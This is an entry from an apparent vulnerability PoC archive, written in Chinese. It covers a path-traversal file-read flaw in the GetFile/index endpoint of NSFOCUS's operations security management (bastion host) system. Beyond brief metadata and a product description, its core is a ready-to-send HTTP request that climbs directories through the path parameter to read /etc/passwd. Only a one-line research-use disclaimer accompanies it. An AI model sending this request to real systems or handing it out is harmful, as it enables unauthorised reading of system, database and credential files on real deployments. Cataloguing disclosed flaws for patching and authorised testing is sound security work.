---
title: 绿盟运维安全管理系统 GetFile/index 接口 path 参数文件读取漏洞
cve: ''
severity: 高危
type: 文件读取
vendor: 绿盟
product: 绿盟运维安全管理系统
published: '2023-08-09'
poc: Public
language: http
source: https://gobysec.net/updates#NSFOCUS
biupoc_url: https://poc.biu.life/ti/99BChKN-K57E1qytt77MQ4UJjAC9zQn9PxlzygJqdZPZhXiIqPscWH59DzCAPiFmCu241TE8XdBEoWC_Qnl2G9_jJqjTyrNnRPMhD_XsfgNphRjgt5YWxzRTV6Xwwv3T2Rimw86mrt3gB0xR
references:
- https://gobysec.net/updates#NSFOCUS
---

# 绿盟运维安全管理系统 GetFile/index 接口 path 参数文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/99BChKN-K57E1qytt77MQ4UJjAC9zQn9PxlzygJqdZPZhXiIqPscWH59DzCAPiFmCu241TE8XdBEoWC_Qnl2G9_jJqjTyrNnRPMhD_XsfgNphRjgt5YWxzRTV6Xwwv3T2Rimw86mrt3gB0xR) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取
- **影响产品**：绿盟运维安全管理系统
- **收录日期**：2023-08-09
- **PoC 状态**：Public

## 描述

绿盟运维安全管理系统（俗称堡垒机，英文简称OSMS）以满足等级保护下“身份鉴别、访问控制、安全审计”等监管要求为核心，基于“账号、认证、授权和审计”4A管理理念，采用三权分立和最小访问权限原则，实现精准的事前识别、精细的事中控制和精确的事后审计。攻击者可以利用此漏洞读取系统重要文件，如数据库配置文件和系统配置文件等。这可能导致网站极度不安全。

## PoC

```http
GET /webconf/GetFile/index?path=../../../../../../../../../../../../../../etc/passwd HTTP/1.1
Host: 
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.8,zh-TW;q=0.7,zh-HK;q=0.5,en-US;q=0.3,en;q=0.2
Connection: keep-alive
Cookie: PHPSESSID=4d44c08bdf4492b7877f79ffa7122d3c
Sec-Fetch-Dest: document
Sec-Fetch-Mode: navigate
Sec-Fetch-Site: none
Sec-Fetch-User: ?1
Upgrade-Insecure-Requests: 1
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10.15; rv:109.0) Gecko/20100101 Firefox/116.0
```

独立文件：[`pocs/2023/2023_绿盟运维安全管理系统-getfile-index-接口-path-参数文件读取漏洞.http`](../../pocs/2023/2023_绿盟运维安全管理系统-getfile-index-接口-path-参数文件读取漏洞.http)


## 参考链接

- https://gobysec.net/updates#NSFOCUS
